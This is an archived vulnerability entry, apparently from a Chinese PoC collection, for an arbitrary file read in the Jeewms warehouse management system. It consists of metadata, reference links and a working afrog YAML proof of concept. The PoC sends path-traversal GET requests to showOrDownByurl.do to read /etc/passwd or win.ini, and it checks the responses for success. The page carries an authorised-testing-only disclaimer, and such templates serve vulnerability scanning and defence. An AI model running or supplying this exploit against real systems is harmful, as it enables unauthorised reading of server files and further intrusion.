---
title: 'jeewms-showordownbyurl-fileread: Jeewms Showordownbyurl fileread'
cve: ''
severity: 高危
type: ''
vendor: jeewms
product: Jeewms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeewms-showordownbyurl-fileread.yaml
biupoc_url: https://poc.biu.life/ti/3HnWKFcaaCpf-JZwkkZTF5bIozoTd7kisb1PAIMXPvMeA1BQVo-91rmoi6Mk8Ll5G14PfLTET6pOtu6VayQZn5oQAw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeewms-lfi.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/JEEWMS-Arbitrary-File-Read-Vulnerability.json
- https://www.ddosi.org/afrog/
- https://github.com/tzwlhack/Vulnerability/blob/main/JEEWMS%20%E6%9C%AA%E6%8E%88%E6%9D%83%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E5%85%AC%E4%BC%97%E5%8F%B7%E6%96%87%E7%AB%A0%E3%80%91bugs/JEEWMS%20%E4%BB%93%E5%BA%93%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E5%92%8C%E6%9C%AA%E6%8E%88%E6%9D%83%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cve.imfht.com/poc_detail/c7ddd2ba7e34ebabff73507a2dfb8f219120dd24
---

# jeewms-showordownbyurl-fileread: Jeewms Showordownbyurl fileread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3HnWKFcaaCpf-JZwkkZTF5bIozoTd7kisb1PAIMXPvMeA1BQVo-91rmoi6Mk8Ll5G14PfLTET6pOtu6VayQZn5oQAw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jeewms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jeewms Showordownbyurl fileread

## PoC

```yaml
id: jeewms-showordownbyurl-fileread

info:
  name: Jeewms Showordownbyurl fileread
  author: B1anda0
  severity: high
  verified: true
  description: |-
    Jeewms Showordownbyurl fileread
  tags: jeewms,fileread
  created: 2023/12/05

rules:
  linux0:
    request:
      method: GET
      path: /systemController/showOrDownByurl.do?down=&dbPath=../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  windows0:
    request:
      method: GET
      path: /systemController/showOrDownByurl.do?down=&dbPath=../../../../../Windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: linux0() || windows0()
```

独立文件：[`pocs/2025/2025_jeewms-showordownbyurl-fileread-jeewms-showordownbyurl-fileread.yaml`](../../pocs/2025/2025_jeewms-showordownbyurl-fileread-jeewms-showordownbyurl-fileread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeewms-showordownbyurl-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeewms-lfi.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/JEEWMS-Arbitrary-File-Read-Vulnerability.json
- https://www.ddosi.org/afrog/
- https://github.com/tzwlhack/Vulnerability/blob/main/JEEWMS%20%E6%9C%AA%E6%8E%88%E6%9D%83%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E5%85%AC%E4%BC%97%E5%8F%B7%E6%96%87%E7%AB%A0%E3%80%91bugs/JEEWMS%20%E4%BB%93%E5%BA%93%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E5%92%8C%E6%9C%AA%E6%8E%88%E6%9D%83%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cve.imfht.com/poc_detail/c7ddd2ba7e34ebabff73507a2dfb8f219120dd24
